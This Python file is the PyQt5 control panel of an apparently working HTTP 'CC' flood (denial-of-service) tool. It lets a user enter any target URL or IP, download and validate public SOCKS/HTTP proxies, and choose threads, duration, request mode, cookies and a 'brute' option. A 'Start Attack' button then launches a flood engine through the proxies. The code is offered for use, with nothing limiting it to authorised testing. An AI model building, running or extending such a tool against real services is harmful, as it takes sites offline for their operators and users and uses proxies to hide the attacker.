"""CC / HTTP Proxy Flood parameter panel."""

import logging
import os
import threading

from PyQt5 import QtCore, QtWidgets

from stress.core.interface import AttackConfig, MAX_DURATION, MAX_THREADS
from stress.engines.cc_flood import CcFloodEngine
from stress.net.target import resolve_target
from stress.net.proxy import (
    DownloadProxies, check_list, check_socks, save_proxies,
)

log = logging.getLogger(__name__)


class CcFloodPage(QtWidgets.QWidget):
    """Parameter panel for the CC / HTTP proxy flood vector."""

    _sig_progress = QtCore.pyqtSignal(int)
    _sig_log = QtCore.pyqtSignal(str)

    def __init__(self, parent: QtWidgets.QWidget | None = None) -> None:
        super().__init__(parent)
        self._engine: CcFloodEngine | None = None
        self._sig_progress.connect(self._on_progress)
        self._sig_log.connect(self._append_log)
        self._build_ui()

    # ------------------------------------------------------------------
    # UI construction
    # ------------------------------------------------------------------

    def _build_ui(self) -> None:
        root = QtWidgets.QVBoxLayout(self)
        root.setContentsMargins(12, 12, 12, 12)
        root.setSpacing(8)

        form = QtWidgets.QFormLayout()
        form.setSpacing(8)

        # Input type selector (URL ↔ IP/Host)
        self.input_type_combo = QtWidgets.QComboBox()
        self.input_type_combo.addItems(["URL", "IP / Host"])
        self.input_type_combo.currentTextChanged.connect(self._on_input_type_changed)
        form.addRow("Input Type:", self.input_type_combo)

        # Target (URL or IP / host)
        self.url_edit = QtWidgets.QLineEdit()
        self.url_edit.setPlaceholderText("http://192.168.1.1  or  https://target.local")
        form.addRow("Target:", self.url_edit)

        # Mode
        self.mode_combo = QtWidgets.QComboBox()
        self.mode_combo.addItems(["cc", "post", "head"])
        form.addRow("Attack Mode:", self.mode_combo)

        # Proxy type
        self.proxy_type_combo = QtWidgets.QComboBox()
        self.proxy_type_combo.addItems(["5 (SOCKS5)", "4 (SOCKS4)", "http"])
        form.addRow("Proxy Type:", self.proxy_type_combo)

        # Proxy file row
        proxy_row = QtWidgets.QHBoxLayout()
        self.proxy_file_edit = QtWidgets.QLineEdit("proxy.txt")
        browse_btn = QtWidgets.QPushButton("Browse…")
        browse_btn.clicked.connect(self._browse_proxy_file)
        proxy_row.addWidget(self.proxy_file_edit)
        proxy_row.addWidget(browse_btn)
        form.addRow("Proxy File:", proxy_row)

        # Download / Check proxies
        dl_row = QtWidgets.QHBoxLayout()
        self.dl_btn = QtWidgets.QPushButton("⬇  Download Proxies")
        self.dl_btn.clicked.connect(self._download_proxies)
        self.chk_btn = QtWidgets.QPushButton("✔  Check Proxies")
        self.chk_btn.clicked.connect(self._check_proxies)
        dl_row.addWidget(self.dl_btn)
        dl_row.addWidget(self.chk_btn)
        form.addRow(dl_row)

        # Threads / Duration
        spin_row = QtWidgets.QHBoxLayout()
        self.thr_spin = QtWidgets.QSpinBox()
        self.thr_spin.setRange(1, MAX_THREADS)
        self.thr_spin.setValue(100)
        self.thr_spin.setPrefix("Threads: ")
        self.dur_spin = QtWidgets.QSpinBox()
        self.dur_spin.setRange(1, MAX_DURATION)
        self.dur_spin.setValue(60)
        self.dur_spin.setPrefix("Duration: ")
        self.dur_spin.setSuffix(" s")
        spin_row.addWidget(self.thr_spin)
        spin_row.addWidget(self.dur_spin)
        form.addRow(spin_row)

        # Brute mode
        self.brute_chk = QtWidgets.QCheckBox("Brute mode (TCP_NODELAY)")
        form.addRow(self.brute_chk)

        # Cookies
        self.cookies_edit = QtWidgets.QLineEdit()
        self.cookies_edit.setPlaceholderText("id=xxx; session=yyy")
        form.addRow("Cookies:", self.cookies_edit)

        # POST data
        self.data_edit = QtWidgets.QPlainTextEdit()
        self.data_edit.setMaximumHeight(60)
        self.data_edit.setPlaceholderText("POST body (post mode only)")
        form.addRow("POST Data:", self.data_edit)

        root.addLayout(form)

        # Start / Stop
        btn_row = QtWidgets.QHBoxLayout()
        self.start_btn = QtWidgets.QPushButton("▶  Start Attack")
        self.start_btn.clicked.connect(self._start)
        self.stop_btn = QtWidgets.QPushButton("■  Stop")
        self.stop_btn.clicked.connect(self._stop)
        self.stop_btn.setEnabled(False)
        btn_row.addWidget(self.start_btn)
        btn_row.addWidget(self.stop_btn)
        root.addLayout(btn_row)

        # Progress bar
        self.progress_bar = QtWidgets.QProgressBar()
        self.progress_bar.setRange(0, 100)
        root.addWidget(self.progress_bar)

        # Log output
        self.log_edit = QtWidgets.QPlainTextEdit()
        self.log_edit.setReadOnly(True)
        self.log_edit.setMaximumHeight(120)
        self.log_edit.setPlaceholderText("Log output…")
        root.addWidget(self.log_edit)

    # ------------------------------------------------------------------
    # Slots
    # ------------------------------------------------------------------

    def _browse_proxy_file(self) -> None:
        path, _ = QtWidgets.QFileDialog.getOpenFileName(
            self, "Select proxy file", "", "Text files (*.txt);;All files (*)"
        )
        if path:
            self.proxy_file_edit.setText(path)

    def _proxy_ver(self) -> str:
        txt = self.proxy_type_combo.currentText()
        if txt.startswith("4"):
            return "4"
        elif txt.startswith("5"):
            return "5"
        return "http"

    def _download_proxies(self) -> None:
        ver = self._proxy_ver()
        out_file = self.proxy_file_edit.text().strip() or "proxy.txt"
        self._append_log(f"Downloading {ver} proxies…")
        self.dl_btn.setEnabled(False)

        def _worker() -> None:
            proxies = DownloadProxies(ver)
            save_proxies(proxies, out_file)
            self._sig_log.emit(
                f"Downloaded {len(proxies)} proxies → {out_file}"
            )
            QtCore.QMetaObject.invokeMethod(
                self.dl_btn, "setEnabled",
                QtCore.Qt.QueuedConnection,
                QtCore.Q_ARG(bool, True),
            )

        threading.Thread(target=_worker, daemon=True).start()

    def _check_proxies(self) -> None:
        out_file = self.proxy_file_edit.text().strip() or "proxy.txt"
        if not os.path.exists(out_file):
            self._append_log(f"Proxy file not found: {out_file}")
            return
        ver = self._proxy_ver()
        self._append_log(f"Checking proxies in {out_file}…")
        self.chk_btn.setEnabled(False)

        def _worker() -> None:
            proxies = check_list(out_file)
            valid = check_socks(3, ver, proxies)
            save_proxies(valid, out_file)
            self._sig_log.emit(
                f"Check complete: {len(valid)}/{len(proxies)} proxies alive → {out_file}"
            )
            QtCore.QMetaObject.invokeMethod(
                self.chk_btn, "setEnabled",
                QtCore.Qt.QueuedConnection,
                QtCore.Q_ARG(bool, True),
            )

        threading.Thread(target=_worker, daemon=True).start()

    def _start(self) -> None:
        text = self.url_edit.text().strip()
        if not text:
            QtWidgets.QMessageBox.warning(self, "Input Error", "Target is required.")
            return

        mode = "ip" if self.input_type_combo.currentText() == "IP / Host" else "url"
        try:
            rt = resolve_target(
                text,
                mode=mode,
                default_port=80,
                default_scheme="http",
                resolve_dns=False,   # CC reaches the target via proxy — keep the hostname
            )
        except ValueError as exc:
            QtWidgets.QMessageBox.warning(self, "Target Error", str(exc))
            return
        target, path, port, protocol = rt.host, rt.path, rt.port, rt.scheme

        out_file = self.proxy_file_edit.text().strip() or "proxy.txt"
        if not os.path.exists(out_file):
            QtWidgets.QMessageBox.warning(
                self, "Proxy Error",
                f"Proxy file not found: {out_file}\n"
                "Please download or specify a valid proxy file."
            )
            return

        proxies = check_list(out_file)
        if not proxies:
            QtWidgets.QMessageBox.warning(
                self, "Proxy Error",
                "No valid proxies found in file. Please download / check proxies first."
            )
            return

        ver = self._proxy_ver()
        proxy_type_map = {"4": 4, "5": 5, "http": 0}

        try:
            cfg = AttackConfig(
                target_ip=target,
                target_port=port,
                duration=self.dur_spin.value(),
                thread_count=self.thr_spin.value(),
            )
        except ValueError as exc:
            QtWidgets.QMessageBox.warning(self, "Config Error", str(exc))
            return

        self._engine = CcFloodEngine(
            cfg,
            on_progress=self._sig_progress.emit,
            path=path,
            protocol=protocol,
            mode=self.mode_combo.currentText(),
            proxy_type=proxy_type_map[ver],
            proxies=proxies,
            data=self.data_edit.toPlainText(),
            cookies=self.cookies_edit.text(),
            brute=self.brute_chk.isChecked(),
        )
        self._engine.start()

        self.start_btn.setEnabled(False)
        self.stop_btn.setEnabled(True)
        self.progress_bar.setValue(0)
        self._append_log(
            f"Attacking {protocol}://{target}:{port}{path} | mode={self.mode_combo.currentText()} "
            f"proxies={len(proxies)} threads={self.thr_spin.value()}"
        )

    def _stop(self) -> None:
        if self._engine:
            self._engine.stop()
        self._reset_ui(done=False)

    @QtCore.pyqtSlot(int)
    def _on_progress(self, pct: int) -> None:
        self.progress_bar.setValue(pct)
        if pct >= 100:
            self._reset_ui(done=True)

    @QtCore.pyqtSlot(str)
    def _append_log(self, msg: str) -> None:
        self.log_edit.appendPlainText(f"> {msg}")

    # ------------------------------------------------------------------
    # Helpers
    # ------------------------------------------------------------------

    def _reset_ui(self, *, done: bool) -> None:
        self.start_btn.setEnabled(True)
        self.stop_btn.setEnabled(False)
        self._append_log("Complete (100%)" if done else "Stopped")

    def _on_input_type_changed(self, mode: str) -> None:
        if mode == "URL":
            self.url_edit.setPlaceholderText(
                "http://192.168.1.1  or  https://target.local"
            )
        else:
            self.url_edit.setPlaceholderText("192.168.1.1  or  192.168.1.1:8080/path")
